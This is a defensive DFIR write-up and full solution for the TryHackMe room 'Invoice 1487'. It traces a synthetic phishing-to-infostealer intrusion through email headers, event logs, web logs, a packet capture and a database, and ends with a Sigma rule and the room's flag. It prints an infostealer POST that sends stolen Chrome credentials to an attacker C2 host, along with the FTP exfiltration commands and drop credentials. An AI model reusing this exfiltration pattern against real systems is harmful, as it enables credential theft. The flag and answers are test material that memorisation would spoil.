<p align="center">
  <img src="assets/banner.svg" width="820" alt="Invoice 1487 — TryHackMe write-up">
</p>

<p align="center">
  <img src="https://img.shields.io/badge/TRYHACKME-1a0633?style=for-the-badge&labelColor=FF2A6D">
  <img src="https://img.shields.io/badge/EASY-1a0633?style=for-the-badge&labelColor=00F0FF">
  <img src="https://img.shields.io/badge/DFIR-1a0633?style=for-the-badge&labelColor=A479C4">
  <img src="https://img.shields.io/badge/BLUE_TEAM-1a0633?style=for-the-badge&labelColor=A479C4">
</p>

> [!WARNING]
> **Spoiler warning.** This is the full solution for the [Invoice 1487](https://tryhackme.com/room/invoice1487) room on TryHackMe.
> If you haven't attempted it yet, stop here — the process is the point.

---

## Overview

> [!NOTE]
> **TL;DR** — A finance clerk at a mid-size distributor pays an invoice that was never issued. Seven artifacts, one intrusion, one detection rule at the end. A RedLine infostealer lifts saved credentials from Chrome and POSTs them to C2 ninety minutes before the login; the attacker walks in with a valid password, plants a backdoor admin, exports the entire customer table over cleartext FTP, and clears the log. One control breaks the chain: **MFA**.

Everything is offline file analysis. No VM, no VPN — seven artifacts and a text editor.

---

## Task 2 · Patient Zero

The `.eml` opens in any text editor. Three headers do the work.

**Sending domain.** The `From` header reads:

```text
From: "NordVita Billing Department" <invoices@nordvita-billing.com>
```

Against a real domain of `nordvita.com`, that is `nordvita-billing.com` — plausible enough to survive a glance, which is the entire point.

Worth noting the `Reply-To` points somewhere different again (`securemail-transfer.net`). Replies would leave the conversation entirely. That is a separate trick in the same message, and a common wrong answer to question 1.

**SPF result.** In the authentication results block:

```text
spf=fail (mx01.nordvita.com: domain of nordvita-billing.com does not
 designate 185.243.115.87 as permitted sender)
```

`fail`. `dkim=none` and `dmarc=fail` sit alongside it. The mail server knew this was forged and delivered it anyway — worth sitting with for a moment: SPF failing is not the same as SPF blocking.

**Origin.** `X-Originating-IP: [185.243.115.87]`, matching the first `Received` hop. This address turns up in four more tasks.

> [!TIP]
> The body displays `https://nordvita.com/invoices/...` while `href` points at `http://185.243.115.87/invoices/download`. The message is quoted-printable encoded, so `=3D` is `=` and a trailing `=` is a soft line break — reassemble before reading.

---

## Task 3 · Do Not Detonate

Hash the sample, do not run it:

```bash
sha256sum sample.bin
certutil -hashfile sample.bin SHA256    # Windows
```

Search the result in `threat_feed.csv`:

```text
sha256,12a305b65a1bf785bcdaf59cffd61c3b80205e925ba82276e993ffaf9b11d081,RedLine Stealer,infostealer,high,...
```

**RedLine Stealer**, an infostealer.

The reference card is where the room's first real point lands. RedLine enumerates browser profiles, extracts saved credentials and cookies, and POSTs the lot to its C2 inside a couple of minutes.

So Anna's nineteen-character password was never attacked. It was read out of Chrome's credential store and handed over. Password strength defends against guessing. It does nothing against theft — and you are about to see exactly what that looks like on the wire in Task 6.

The feed also lists `185.243.115.87` as a RedLine C2 and `nordvita-billing.com` as an associated typosquatting domain. Same infrastructure as the email.

---

## Task 4 · The Door Opens

Event Viewer: *Action → Open Saved Log*. Double-clicking the file does not work. On Linux, `evtx_dump` or python-evtx.

Relevant IDs: 4624 successful logon, 4625 failed logon, 4720 account created, 4732 member added to group, 1102 audit log cleared.

**Failed logons from the attacker.** Filtering on 4625 leaves twelve events. Twelve is the wrong answer. Five of them carry internal source addresses in `10.10.0.0/16` — staff mistyping passwords across the working day. Reading the `Source Network Address` field inside each event leaves **7** from `185.243.115.87`, clustered between 11:02 and 11:06 against `administrator`, `admin`, `backup`, `svc_admin`, `finance`, `office`, `test`.

Generic username guessing. All of it failed.

**First successful logon.** Filter 4624, find the external source:

```text
Account Name:                a.kovalenko
Source Network Address:      185.243.115.87
Event Time (incident):       2026-03-17 11:07:48
```

**11:07:48** — and this is the moment the room is built around. Seven failures against accounts the attacker guessed at, then immediate success against Anna's. No failures against hers at all. They were not guessing her password. They had it, courtesy of Task 3.

> [!NOTE]
> Timestamps come from the `Event Time (incident)` line; the log was reconstructed, so the Event Viewer column shows generation time.

**Persistence.** Event 4720 at 11:23:19: account `svc_backup`, display name "Backup Service", password never expires, created by `a.kovalenko` from the external address. The naming is deliberate camouflage — the domain has a genuine `svc_reports` service account, visible later in the database.

Event 4732 at 11:24:02 adds it to **Administrators**. Forty-three seconds apart. Anna's account is now disposable: resetting her password does not evict the intruder.

**Cleanup.** Event 1102 at 12:05:16, by `svc_backup`. The event body notes that 1102 is always written even when the log is cleared, so the attempt to erase the trail is itself the most conspicuous entry in the file.

---

## Task 5 · Thirty-Eight Thousand Lines

```powershell
(Select-String -Path access.log -Pattern "185.243.115.87").Count
```

```bash
grep -c "185.243.115.87" access.log
```

Twenty-one lines out of 38,341. Dump them to a file and read them in order — that is the whole task.

**The seam.** Up to 11:40:33 every request carries a Chrome user agent: `/admin` 403, `/admin/users` 403, `/settings/permissions` 403, `/export` 404, `/api/v1/export` 404. Someone clicking around and guessing at URLs, without prior knowledge of the application.

From 11:44:19 the user agent changes to **`python-requests/2.31.0`**. Not a browser. Automation took over.

**The export.** Response sizes escalate — `?limit=100` returns 184 KB, `?limit=1000` returns 918 KB, `?limit=10000` gets a 413, `/export/customers` gets a 400 — and then:

```text
"GET /export/customers?format=csv HTTP/1.1" 200 1276928
```

**1276928 bytes** at 11:48:53. Typical responses on this server run 5–35 KB. Two orders of magnitude out, on a Tuesday lunchtime, and nothing alerted.

---

## Task 6 · On The Wire

> [!TIP]
> Set *View → Time Display Format → Time of Day* first, or every time you report is offset from the start of the capture.

**Exfiltration.** Filter `ftp`. The Info column shows the conversation in clear:

```text
Request:  USER nv_drop
Request:  PASS Dr0pZ0ne!2026
Request:  CWD /upload/nv
Request:  STOR customer_export.zip
Response: 226 Transfer complete
```

Password **`Dr0pZ0ne!2026`**, file **`customer_export.zip`**, destination `185.243.115.87`, at 11:52:30. FTP carries credentials in plaintext; FTPS and SFTP exist precisely because of this.

Data confirmed to have left the network. That is the finding that triggers regulatory notification.

**The morning conversation.** Filter `http.request.method == "POST"`. One packet, 09:41:35, to the same address. *Follow → TCP Stream*:

```http
POST /gate.php HTTP/1.1
Host: gate.nordvita-billing.com

=== NV-FIN-04 | Windows 10 Pro 22H2 | en-GB ===
user: a.kovalenko
--- Chrome / Login Data ---
url: https://crm.nordvita.com/login | login: a.kovalenko | pass: Spring2026!Finance
url: https://mail.nordvita.com     | login: a.kovalenko@nordvita.com | pass: Spring2026!Finance
--- Cookies: 41 exported ---
```

There it is. 09:41:35, credentials leave. 11:07:48, they are used. Task 3's family card, visible on the wire, ninety minutes before anything else happened.

---

## Task 7 · How Bad Is It

Filter `access_log` on the attacker's address — four rows, with counts climbing 100 → 1000 → **4812** → 500. The middle one is `EXPORT` on `customers` at 11:48:53, matching the web log to the second.

**4812 records.** `SELECT COUNT(*) FROM customers` returns 4812 as well: the export was the entire table, not a slice.

```sql
SELECT COUNT(*) FROM users WHERE mfa_enabled = 'no';
```

**15**, out of seventeen accounts.

Then the question that makes the room:

```sql
SELECT login, department FROM users WHERE mfa_enabled = 'yes';
```

`r.holm` and `l.schmidt`. Both IT.

The people who understood the threat model protected their own accounts and rolled it out to nobody else. Anna was in the other fifteen.

The `customers` schema — `contact_person`, `national_id`, `email`, `phone` — sets up the last question.

---

## Task 8 · Encoded Is Not Encrypted

Paste the block into CyberChef. `From Base64` produces hexadecimal, not text; that is the second layer, not a mistake. Add `From Hex` beneath it:

```text
company_name,contact_person,national_id,email,phone,city
NovaTrade Ltd.,Barbara King,03873341059,barbara.king@novatrade.com,...
```

**`national_id`** is the column that uniquely identifies a natural person. Names, emails and phone numbers are personal data; a national identifier is the one that enables identity fraud outright.

The decode needed no key, no password and under a minute. Encoding changes representation and anyone can reverse it. Encryption requires a secret. These records crossed the internet with neither.

> [!WARNING]
> Under GDPR that is a notifiable breach — 72 hours from awareness, so by 14:20 on 20 March — and the absence of encryption is an aggravating factor rather than a neutral detail.

---

## Task 9 · Write The Rule

The detection problem: match account creation (4720) from outside `10.10.0.0/16`, without flagging IT's legitimate account creation from inside it.

Three obvious approaches fail, and the log sets are built to prove it.

**Event ID alone** catches all three attack events and also three legitimate creations by `r.holm` and `l.schmidt` from `10.10.1.x`. Three false positives on forty-six clean events, which in production is a rule that gets muted.

**IP address alone** misses one attack event entirely and picks up the 4624, 4625 and 4634 events sharing that address.

**Event ID plus the attacker's IP hardcoded** looks clean until you notice the attack spans two addresses — the February event came from `91.219.238.44`. Hardcoding is how you write a rule that detects exactly one incident, the one you already found.

What works is an allowlist on the internal range:

```yaml
detection:
  selection:
      EventID: 4720
  filter:
      IpAddress|startswith: '10.10.'
  condition: selection and not filter
```

```text
==========================================================
 SIGMA RULE CHECK
==========================================================

[1] Attack detection    3 / 3 events

[2] False positives     0 / 46 events

# RESULT: RULE PASSES
```

Your flag:

```text
THM{sigma_detects_4720************************}
```

The flag is only printed when both conditions hold at once, so there is no way to obtain it with a rule that either misses attack events or generates false positives.

Note what the working rule does *not* contain: any attacker-specific indicator. It describes a behaviour — account creation from outside the perimeter — and would fire on the next intrusion from an address nobody has seen yet. That distinction, between indicator matching and behavioural detection, is the thing worth taking away from this room.

---

## The chain

| Time        | Event                             | Tactic               |
| ----------- | --------------------------------- | -------------------- |
| 09:14:22    | Phishing email delivered          | Initial Access       |
| 09:41:07    | Attachment executed               | Execution            |
| 09:41:35    | Credentials POSTed to C2          | Credential Access    |
| 11:02–11:06 | Seven failed logons               | Discovery            |
| 11:07:48    | Successful logon, stolen password | Initial Access       |
| 11:23:19    | `svc_backup` created              | Persistence          |
| 11:24:02    | Added to Administrators           | Privilege Escalation |
| 11:31–11:47 | CRM reconnaissance                | Discovery            |
| 11:48:53    | 4,812 records exported            | Collection           |
| 11:52:30    | Uploaded over cleartext FTP       | Exfiltration         |
| 12:05:16    | Audit log cleared                 | Defense Evasion      |

> [!NOTE]
> **One control breaks it: MFA, at 11:07:48.** The password was valid. It was also stolen, which no amount of length or entropy prevents. A second factor turns a successful authentication into a failed one, and everything downstream — the backdoor account, the privilege escalation, the export, the exfiltration, the notification of 4,812 people — never happens. Fifteen of seventeen accounts did not have it. The two that did belonged to the team that chose the control.

---

## Lessons learned

- **Password strength is orthogonal to credential theft.** A nineteen-character password read out of Chrome's store is as useful to an attacker as a weak one. MFA, not entropy, is the control that mattered here.
- **SPF `fail` ≠ SPF block.** Authentication results only inform policy; if the receiver delivers on fail, the check bought nothing. Read the whole auth block, not just the verdict.
- **Detect behaviour, not indicators.** Hardcoding the attacker's IP produces a rule that catches exactly one incident. An allowlist on the trusted range catches the *class* — account creation from outside the perimeter — including the next actor you've never seen.
- **Encoding is not encryption.** Base64-over-hex reverses in under a minute with no key. If it crosses the wire without a secret, treat it as plaintext — and, under GDPR, as a notifiable breach.

---

## Loot

| | |
|---|---|
| 🚩 Checker flag | `THM{sigma_detects_4720************************}` |

---

<p align="center">
  <a href="https://github.com/AnimSparrow">
    <img src="assets/more_writeups.svg" width="360" alt="More write-ups">
  </a>
</p>

<p align="center">
  <sub>All data in this room is synthetic. Company, personnel, identifiers and addresses are invented.</sub>
</p>
